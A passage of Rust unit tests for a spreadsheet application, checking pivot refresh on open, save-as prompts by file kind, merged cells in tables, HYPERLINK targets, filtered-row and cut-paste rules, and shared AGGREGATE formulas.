    sh.set_cell(CellRef::parse("A1").unwrap(), Cell::value(Value::Text("Region".into())));
    sh.set_cell(CellRef::parse("B1").unwrap(), Cell::value(Value::Text("Sales".into())));
    sh.set_cell(CellRef::parse("A2").unwrap(), Cell::value(Value::Text("North".into())));
    sh.set_cell(CellRef::parse("B2").unwrap(), Cell::value(Value::Number(10.0)));
    sh.set_cell(CellRef::parse("A3").unwrap(), Cell::value(Value::Text("South".into())));
    sh.set_cell(CellRef::parse("B3").unwrap(), Cell::value(Value::Number(20.0)));

    let make_pt = |id: u32, name: &str, source: &str, anchor: &str, last_range: Option<&str>| PivotTable {
        id,
        name: name.into(),
        source: source.into(),
        anchor: CellRef::parse(anchor).unwrap(),
        rows: vec![PivotField { source_col: "Region".into(), ..Default::default() }],
        values: vec![PivotValue { source_col: "Sales".into(), name: "Sum of Sales".into(), func: PivotFunc::Sum, ..Default::default() }],
        last_range: last_range.and_then(gridcraft_core::RangeRef::parse),
        ..Default::default()
    };

    // 1. Pivot with `last_range: None` and a formula referencing its grand total (`E4`).
    sh.pivots.push(make_pt(1, "PT_None", "Sheet1!$A$1:$B$3", "D1", None));
    // 2. Pivot with `last_range: Some(G1:G1)` whose target cells are completely empty.
    sh.pivots.push(make_pt(2, "PT_EmptyRange", "Sheet1!$A$1:$B$3", "G1", Some("G1:G1")));
    // 3. Pivot whose `last_range` already has cached cell content: must not be overwritten.
    sh.pivots.push(make_pt(3, "PT_Populated", "Sheet1!$A$1:$B$3", "J1", Some("J1:K2")));
    sh.set_cell(CellRef::parse("J1").unwrap(), Cell::value(Value::Text("CachedHeader".into())));
    // 4. Pivot with an unresolvable source and `last_range: None`: refresh fails gracefully.
    sh.pivots.push(make_pt(4, "PT_BadSource", "MissingSheet!$A$1:$B$3", "M1", None));
    // Formula depending on the refreshed first PivotTable (`E4` = 30).
    sh.set_cell(CellRef::parse("C1").unwrap(), Cell::formula(Formula::new("=E4*2")));
    // Unrelated formula with a saved cached value that differs from a fresh evaluation: must stay as saved.
    let mut unrelated = Cell::formula(Formula::new("=1+1"));
    unrelated.value = Value::Number(99.0);
    sh.set_cell(CellRef::parse("C2").unwrap(), unrelated);

    let doc = crate::DocState::from_saved(wb.clone(), None, "Saved.xlsx".into(), crate::Trust::FromFile);
    let sh = doc.wb.sheet(0).unwrap();
    assert_eq!(sh.value(CellRef::parse("E4").unwrap()), Value::Number(30.0), "last_range=None pivot populated");
    assert_eq!(sh.value(CellRef::parse("H4").unwrap()), Value::Number(30.0), "empty last_range pivot populated");
    assert_eq!(sh.value(CellRef::parse("J1").unwrap()), Value::Text("CachedHeader".into()), "populated pivot preserved");
    assert_eq!(sh.value(CellRef::parse("C1").unwrap()), Value::Number(60.0), "dependent formula recalculated after refresh");
    assert_eq!(sh.value(CellRef::parse("C2").unwrap()), Value::Number(99.0), "unrelated saved formula value preserved");

    // `DocState::new` (`file.open`) also populates empty pivot targets and recalculates everything.
    let doc_new = crate::DocState::new(wb, None, "Opened.xlsx".into(), crate::Trust::FromFile);
    let sh_new = doc_new.wb.sheet(0).unwrap();
    assert_eq!(sh_new.value(CellRef::parse("E4").unwrap()), Value::Number(30.0), "DocState::new populates last_range=None pivot");
    assert_eq!(sh_new.value(CellRef::parse("C1").unwrap()), Value::Number(60.0), "DocState::new recalculates dependent formula");
    assert_eq!(sh_new.value(CellRef::parse("C2").unwrap()), Value::Number(2.0), "DocState::new recalculates all formulas");
}

#[test]
fn open_content_kind_and_save_dialog_payloads_distinguish_xlsx_from_imports_and_encrypted() {
    let mut src = s();
    src.execute("cell.set", json!({"cell": "A1", "input": "42"})).unwrap();
    let xlsx = crate::io::save_bytes(&src.doc().unwrap().wb, "book.xlsx").unwrap();

    // Untitled workbook: save and saveAs both queue Save As (`saveAs: true`).
    src.take_ui_requests();
    src.execute("file.save", json!({})).unwrap();
    assert_eq!(src.take_ui_requests(), vec![crate::UiRequest::Dialog("saveAs".into(), json!({"saveAs": true}))]);
    src.execute("file.saveAs", json!({})).unwrap();
    assert_eq!(src.take_ui_requests(), vec![crate::UiRequest::Dialog("saveAs".into(), json!({"saveAs": true}))]);

    // Unencrypted .xlsx opened with an .xlsx name or with no extension (sniff fallback) gets
    // content_kind = Some(FileKind::Xlsx), and file.save queues saveAs: false.
    for name in ["Quarterly.xlsx", "Quarterly"] {
        let mut s = s();
        s.execute("file.open", json!({"name": name, "base64": crate::io::base64_encode(&xlsx)})).unwrap();
        assert_eq!(s.doc().unwrap().content_kind, Some(crate::io::FileKind::Xlsx), "{name}");
        s.take_ui_requests();
        s.execute("file.save", json!({})).unwrap();
        assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::Dialog("saveAs".into(), json!({"saveAs": false}))], "{name}");
        s.execute("file.saveAs", json!({})).unwrap();
        assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::Dialog("saveAs".into(), json!({"saveAs": true}))], "{name}");
    }

    // Imported (.xls, .xlsb, .ods), macro/template SpreadsheetML (.xlsm, .xltx, .xltm),
    // encrypted .xlsx, and non-XLSX text files get content_kind = None and queue saveAs: true on file.save.
    for (name, bytes, pw) in [
        ("legacy.xls", xls_fixture(), None),
        ("source.xlsb", xlsb_fixture(), None),
        ("source.ods", ods_fixture(), None),
        ("disguised.xlsx", ods_fixture(), None),
        ("macro.xlsm", xlsx.clone(), None),
        ("template.xltx", xlsx.clone(), None),
        ("Secret.xlsx", encrypted_book("pw-99"), Some("pw-99")),
        ("notes.csv", b"a,b\n1,2\n".to_vec(), None),
    ] {
        let mut s = s();
        let mut params = json!({"name": name, "base64": crate::io::base64_encode(&bytes)});
        if let Some(pw) = pw {
            params["password"] = json!(pw);
        }
        s.execute("file.open", params).unwrap();
        assert_eq!(s.doc().unwrap().content_kind, None, "{name}");
        s.take_ui_requests();
        s.execute("file.save", json!({})).unwrap();
        assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::Dialog("saveAs".into(), json!({"saveAs": true}))], "{name}");
    }
}

#[test]
fn circle_invalid_says_when_its_scan_allowance_ended_early() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[-1]]})).unwrap();
    s.execute("range.setValues", json!({"range": "A200000", "values": [[-1]]})).unwrap();
    s.execute("data.validation", json!({"range": "A1:A5", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    let out = s.execute("data.circleInvalid", json!({})).unwrap();
    assert_eq!((out["invalid"].as_array().map(Vec::len), out["truncated"].as_bool()), (Some(1), Some(false)), "{out}");
    s.execute("data.validation", json!({"range": "A1:A200000", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    let out = s.execute("data.circleInvalid", json!({})).unwrap();
    assert_eq!(out["truncated"].as_bool(), Some(true), "{out}");
}

#[test]
fn history_charges_a_changed_sheets_comment_text() {
    let mut s = s();
    s.execute("review.newNote", json!({"cell": "A1", "text": "n".repeat(30_000), "author": "Example"})).unwrap();
    let older = (*s.doc().unwrap().wb).clone();
    s.execute("cell.set", json!({"cell": "B2", "input": "x"})).unwrap();
    let newer = (*s.doc().unwrap().wb).clone();
    // The older snapshot owns the comment text now that the sheet changed under it.
    assert!(crate::history_retained_bytes(&older, &newer) >= 30_000);
}

#[test]
fn history_charges_the_storage_of_empty_comment_replies() {
    let mut s = s();
    s.execute("review.newComment", json!({"cell": "A1", "text": "c", "author": "Ann"})).unwrap();
    for _ in 0..500 {
        s.execute("review.replyComment", json!({"cell": "A1", "text": "", "author": ""})).unwrap();
    }
    let sheet = s.doc().unwrap().wb.sheet(0).unwrap().clone();
    // 500 replies of no text are still 500 elements.
    assert!(crate::sheet_text_bytes(&sheet) >= 500 * std::mem::size_of::<(String, String)>());
}

#[test]
fn tables_never_hold_merged_cells() {
    // Excel removes a table that contains a merged cell when it opens the file. Merging in a
    // table is refused; making or resizing a table over merged cells unmerges them; pasting into
    // a table skips the merges.
    let base = || {
        let mut s = s();
        s.execute("range.setValues", json!({"range": "A1:D4", "values": [["A", "B", "C", "D"], [1, 2, 3, 4], [5, 6, 7, 8], [9, 10, 11, 12]]}))
            .unwrap();
        s
    };
    let merges = |s: &Session| s.doc().unwrap().wb.active().unwrap().merges.clone();

    let mut s = base();
    s.execute("insert.table", json!({"range": "A1:C4"})).unwrap();
    for id in ["home.mergeCells", "home.mergeCenter", "home.mergeAcross"] {
        for range in ["A2:B2", "A1:B1", "C3:D3"] {
            let e = s.execute(id, json!({"range": range})).unwrap_err().to_string();
            assert!(e.contains("can't merge cells in a table"), "{id} {range}: {e}");
        }
    }
    assert!(merges(&s).is_empty());
    s.execute("home.mergeCells", json!({"range": "E2:F2"})).unwrap();
    assert_eq!(merges(&s), vec![gridcraft_core::RangeRef::parse("E2:F2").unwrap()]);

    // A table over merged cells unmerges them; undo brings them back.
    let mut s = base();
    s.execute("home.mergeCells", json!({"range": "A2:B2"})).unwrap();
    s.execute("home.mergeCells", json!({"range": "C3:D4"})).unwrap();
    s.execute("home.mergeCells", json!({"range": "F1:G1"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:C4"})).unwrap();
    assert_eq!(merges(&s), vec![gridcraft_core::RangeRef::parse("F1:G1").unwrap()]);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(merges(&s).len(), 3);
    s.execute("edit.redo", json!({})).unwrap();

    // Resizing a table over merged cells is refused, as in Excel; the merge stays.
    let mut s = base();
    s.execute("insert.table", json!({"range": "A1:B4", "name": "T"})).unwrap();
    s.execute("home.mergeCells", json!({"range": "C2:D2"})).unwrap();
    let e = s.execute("table.resize", json!({"table": "T", "range": "A1:C4"})).unwrap_err().to_string();
    assert!(e.contains("can't overlap merged cells"), "{e}");
    s.execute("home.unmergeCells", json!({"range": "C2:D2"})).unwrap();
    s.execute("table.resize", json!({"table": "T", "range": "A1:C4"})).unwrap();

    // Merged cells pasted into a table arrive unmerged; elsewhere they stay merged.
    s.execute("home.mergeCells", json!({"range": "E2:F3"})).unwrap();
    s.execute("edit.copy", json!({"range": "E2:F3"})).unwrap();
    s.execute("edit.paste", json!({"at": "A2"})).unwrap();
    s.execute("edit.paste", json!({"at": "H2"})).unwrap();
    assert_eq!(merges(&s), vec![gridcraft_core::RangeRef::parse("E2:F3").unwrap(), gridcraft_core::RangeRef::parse("H2:I3").unwrap()]);

    // The saved file has no merge inside the table.
    let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let bytes = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
    let (back, _) = crate::io::open_bytes("t.xlsx", &bytes).unwrap();
    let sh = back.active().unwrap();
    assert_eq!(sh.tables.len(), 1);
    assert_eq!(sh.tables[0].range, gridcraft_core::RangeRef::parse("A1:C4").unwrap());
    assert!(sh.merges.iter().all(|m| sh.tables.iter().all(|t| !t.range.intersects(m))));
}

#[test]
fn hyperlink_function_makes_a_cell_link() {
    let mut s = s();
    s.link_policy = crate::links::LinkPolicy::Allow;
    s.execute("cell.set", json!({"cell": "A1", "input": "https://example.com/x"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "=HYPERLINK(A1,\"Go\")"})).unwrap();
    s.execute("cell.set", json!({"cell": "C3", "input": "=HYPERLINK(\"google.com\")"})).unwrap();
    s.take_ui_requests();
    s.execute("link.open", json!({"cell": "B2"})).unwrap();
    assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::OpenUrl("https://example.com/x".into())]);
    s.execute("link.open", json!({"cell": "C3"})).unwrap();
    assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::OpenUrl("https://google.com".into())]);
    assert!(s.execute("link.open", json!({"cell": "A1"})).is_err());
    // a scheme-less address with a query, fragment or port opens over https too
    for (cell, input, url) in [
        ("D1", "=HYPERLINK(\"google.com?q=rust\")", "https://google.com?q=rust"),
        ("D2", "=HYPERLINK(\"google.com#results\")", "https://google.com#results"),
        ("D3", "=HYPERLINK(\"example.com:8443/x\")", "https://example.com:8443/x"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        s.execute("link.open", json!({"cell": cell})).unwrap();
        assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::OpenUrl(url.into())], "{input}");
    }
    // a table named like an address stays an internal target
    s.execute("range.setValues", json!({"range": "F1:G2", "values": [["a", "b"], [1, 2]]})).unwrap();
    s.execute("insert.table", json!({"range": "F1:G2", "name": "sales.data"})).unwrap();
    s.execute("cell.set", json!({"cell": "D4", "input": "=HYPERLINK(\"sales.data\")"})).unwrap();
    let link = crate::links::cell_link(&s.doc().unwrap().wb, 0, gridcraft_core::CellRef::parse("D4").unwrap()).unwrap();
    assert_eq!(link.target, "sales.data");
}

/// #1348: the selection a workbook opens with, and the one a sheet gets on its first visit, take
/// a merged active cell whole, as a click on it does: a merge at A1 and one elsewhere. A
/// selection the sheet remembers comes back as it was, even inside a merged cell.
#[test]
fn opening_and_switching_sheets_select_a_merged_active_cell_whole() {
    let mut wb = gridcraft_model::Workbook::new();
    let sh = wb.sheet_mut(0).unwrap();
    sh.set_value(CellRef::new(0, 0), Value::text("Timesheet"));
    sh.merges.push(gridcraft_core::RangeRef::parse("A1:AG1").unwrap());
    sh.merges.push(gridcraft_core::RangeRef::parse("C5:E6").unwrap());
    sh.view_active = CellRef::parse("C5").unwrap();
    let mut second = gridcraft_model::Sheet::new("Sheet2");
    second.merges.push(gridcraft_core::RangeRef::parse("A1:C2").unwrap());
    wb.sheets.push(std::sync::Arc::new(second));
    wb.sheets.push(std::sync::Arc::new(gridcraft_model::Sheet::new("Sheet3")));
    let bytes = gridcraft_xlsx::write_xlsx(&wb).unwrap();
    let sel = |s: &Session| {
        let sel = &s.doc().unwrap().selection;
        (sel.a1(), sel.active.a1())
    };
    let pair = |a: &str, b: &str| (a.to_string(), b.to_string());

    let mut s = Session::new();
    s.execute("file.open", json!({"name": "timesheet.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_eq!(sel(&s), pair("C5:E6", "C5"), "on open, a merge away from A1");

    s.execute("sheet.activate", json!({"sheet": "Sheet2"})).unwrap();
    assert_eq!(sel(&s), pair("A1:C2", "A1"), "first visit of a sheet, a merge at A1");
    s.execute("sheet.activate", json!({"sheet": "Sheet3"})).unwrap();
    assert_eq!(sel(&s), pair("A1", "A1"), "an unmerged A1 stays a single cell");

    // A remembered selection is not expanded again: set one inside Sheet2's merge directly.
    s.execute("sheet.activate", json!({"sheet": "Sheet2"})).unwrap();
    s.doc_mut().unwrap().selection = crate::Selection::at(CellRef::parse("B2").unwrap());
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    assert_eq!(sel(&s), pair("C5:E6", "C5"), "Sheet1's remembered selection");
    s.execute("selection.set", json!({"cell": "B3"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet2"})).unwrap();
    assert_eq!(sel(&s), pair("B2", "B2"), "a remembered selection comes back as it was");
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    assert_eq!(sel(&s), pair("B3", "B3"), "a remembered selection comes back as it was");
}

/// Paste Link would write links to the cells a cut empties, losing them: a cut can't be pasted
/// as links, and nothing changes.
#[test]
fn a_cut_is_not_pasted_as_links() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2]]})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "link": true, "at": "E1"})).is_err());
    assert_eq!((v(&s, "A1"), v(&s, "B1"), v(&s, "E1")), (Value::Number(1.0), Value::Number(2.0), Value::Empty));
}

/// A cut pasted into a row the filter hides would skip every cell it writes, so the cells would
/// leave the sheet with the cut: it is refused and nothing changes. A visible row takes it.
#[test]
fn a_cut_is_not_pasted_into_filtered_rows() {
    let mut s = s();
    let mut rows = vec![json!(["Val", "Tag"])];
    for i in 2..=5 {
        rows.push(json!([format!("v{i}"), if i == 3 { "hide" } else { "keep" }]));
    }
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    s.execute("range.setValues", json!({"range": "E1", "values": [[1, 2]]})).unwrap();
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
    s.execute("edit.cut", json!({"range": "E1:F1"})).unwrap();
    s.execute("selection.set", json!({"range": "A3:B3"})).unwrap();
    assert!(s.execute("edit.paste", json!({})).is_err());
    assert_eq!((v(&s, "E1"), v(&s, "F1")), (Value::Number(1.0), Value::Number(2.0)));
    assert_eq!(v(&s, "A3"), Value::from("v3"));
    s.execute("selection.set", json!({"range": "A4:B4"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!((v(&s, "A4"), v(&s, "B4"), v(&s, "E1")), (Value::Number(1.0), Value::Number(2.0), Value::Empty));
}

/// A taller cut, or one pasted at an explicit cell, goes straight down: refused when a row the
/// filter hides is among the rows it would land on, and nothing changes. A visible place takes it.
#[test]
fn an_anchored_cut_is_not_pasted_over_filtered_rows() {
    let mut s = s();
    let mut rows = vec![json!(["Val", "Tag"])];
    for i in 2..=5 {
        rows.push(json!([format!("v{i}"), if i == 3 { "hide" } else { "keep" }]));
    }
    s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
    s.execute("range.setValues", json!({"range": "A10", "values": [[1, 2], [3, 4]]})).unwrap();
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
    s.execute("edit.cut", json!({"range": "A10:B11"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "A2"})).is_err());
    assert_eq!((v(&s, "A10"), v(&s, "B11")), (Value::Number(1.0), Value::Number(4.0)));
    assert_eq!((v(&s, "A2"), v(&s, "A3")), (Value::from("v2"), Value::from("v3")));
    s.execute("edit.paste", json!({"at": "A4"})).unwrap();
    assert_eq!((v(&s, "A4"), v(&s, "B5"), v(&s, "A10")), (Value::Number(1.0), Value::Number(4.0), Value::Empty));
}

/// Skip Blanks would empty a cut's blank cells along with their note and format, then skip them:
/// a cut takes no Paste Special option, and nothing changes.
#[test]
fn a_cut_is_not_pasted_skipping_blanks() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1]]})).unwrap();
    s.execute("review.newNote", json!({"cell": "B1", "text": "note", "author": "Example"})).unwrap();
    s.execute("home.bold", json!({"range": "B1"})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "skipBlanks": true, "at": "E1"})).is_err());
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let b1 = CellRef::parse("B1").unwrap();
    assert!(sh.comments.contains_key(&b1));
    assert!(d.wb.styles.get(sh.style_id(b1)).font.bold);
    assert_eq!((v(&s, "A1"), v(&s, "E1")), (Value::Number(1.0), Value::Empty));
}

/// Transposing a cut would move references to it as if it were not transposed: refused, and a
/// formula reading the cut cells still reads them.
#[test]
fn a_cut_is_not_pasted_transposed() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2]]})).unwrap();
    s.execute("cell.set", json!({"cell": "H1", "input": "=B1"})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "E5"})).is_err());
    assert_eq!(formula_at(&s, "H1").as_deref(), Some("B1"));
    assert_eq!((v(&s, "A1"), v(&s, "B1"), v(&s, "E5"), v(&s, "E6")), (Value::Number(1.0), Value::Number(2.0), Value::Empty, Value::Empty));
}

/// A cut lands in one place: onto a larger or differently shaped selection it is refused, as in
/// Excel, rather than tiled.
#[test]
fn a_cut_is_not_pasted_over_a_larger_area() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[5]]})).unwrap();
    s.execute("edit.cut", json!({"range": "A1"})).unwrap();
    s.execute("selection.set", json!({"range": "E1:E3"})).unwrap();
    assert!(s.execute("edit.paste", json!({})).is_err());
    assert_eq!((v(&s, "A1"), v(&s, "E1"), v(&s, "E2"), v(&s, "E3")), (Value::Number(5.0), Value::Empty, Value::Empty, Value::Empty));
}

/// A paste operation or a partial paste (values only) of a cut would empty the cut cells and
/// combine or keep only part of them: refused, and nothing changes.
#[test]
fn a_cut_is_not_pasted_with_an_operation_or_in_part() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[5]]})).unwrap();
    s.execute("range.setValues", json!({"range": "E1", "values": [[2]]})).unwrap();
    s.execute("edit.cut", json!({"range": "A1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "operation": "add", "at": "E1"})).is_err());
    assert!(s.execute("edit.pasteSpecial", json!({"what": "values", "at": "E1"})).is_err());
    assert_eq!((v(&s, "A1"), v(&s, "E1")), (Value::Number(5.0), Value::Number(2.0)));
}

/// A refused paste leaves the cut pending: a plain Paste onto one cell, or onto an area of the cut's
/// size, still moves it.
#[test]
fn a_refused_cut_paste_leaves_the_cut_to_paste_plainly() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2]]})).unwrap();
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "E5"})).is_err());
    s.execute("selection.set", json!({"range": "E1"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!((v(&s, "A1"), v(&s, "E1"), v(&s, "F1")), (Value::Empty, Value::Number(1.0), Value::Number(2.0)));
    assert!(s.clipboard.is_none());
    s.execute("edit.cut", json!({"range": "E1:F1"})).unwrap();
    s.execute("selection.set", json!({"range": "C3:D3"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!((v(&s, "E1"), v(&s, "C3"), v(&s, "D3")), (Value::Empty, Value::Number(1.0), Value::Number(2.0)));
}

#[test]
fn xlsx_shared_aggregate_filtered_div_matches_non_shared_cells() {
    use std::io::{Cursor, Write};
    let mut rows = String::new();
    for r in 2..=21u32 {
        let key = if r % 5 == 2 { 3 } else { 1 };
        rows.push_str(&format!(
            r#"<row r="{r}"><c r="A{r}"><v>{key}</v></c><c r="C{r}"><v>{}</v></c><c r="D{r}"><v>{}</v></c><c r="E{r}"><v>{}</v></c></row>"#,
            r * 10,
            r * 100,
            r * 1000
        ));
    }
    rows.push_str(
        r#"<row r="30"><c r="G30"><f t="shared" ref="G30:I30" si="0">AGGREGATE(14,6,C$2:C$21/($A$2:$A$21=3),1)</f></c><c r="H30"><f t="shared" si="0"/></c><c r="I30"><f t="shared" si="0"/></c></row>"#,
    );
    rows.push_str(
        r#"<row r="31"><c r="G31"><f>AGGREGATE(14,6,C$2:C$21/($A$2:$A$21=3),1)</f></c><c r="H31"><f>AGGREGATE(14,6,D$2:D$21/($A$2:$A$21=3),1)</f></c><c r="I31"><f>AGGREGATE(14,6,E$2:E$21/($A$2:$A$21=3),1)</f></c></row>"#,
    );
    let sheet_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>{rows}</sheetData></worksheet>"#
    );
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
    let parts: &[(&str, &[u8])] = &[
        (
            "[Content_Types].xml",
            br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>"#,
        ),
        (
            "_rels/.rels",
            br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>"#,
        ),
        (
            "xl/workbook.xml",
            br#"<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>"#,
        ),
        (
            "xl/_rels/workbook.xml.rels",
            br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>"#,
        ),
        ("xl/worksheets/sheet1.xml", sheet_xml.as_bytes()),
    ];
    for (name, data) in parts {
        zip.start_file(*name, opts).unwrap();
        zip.write_all(data).unwrap();
    }
    let bytes = zip.finish().unwrap().into_inner();
    let (mut wb, _) = crate::io::open_bytes("shared_agg.xlsx", &bytes).unwrap();
    gridcraft_calc::Calc::new().recalc_all(&mut wb);
    let sh = wb.sheet(0).unwrap();
    let val = |a1: &str| sh.value(CellRef::parse(a1).unwrap());
    assert_eq!([val("G30"), val("H30"), val("I30")], [Value::Number(170.0), Value::Number(1700.0), Value::Number(17000.0)]);
    assert_eq!([val("G30"), val("H30"), val("I30")], [val("G31"), val("H31"), val("I31")]);
}
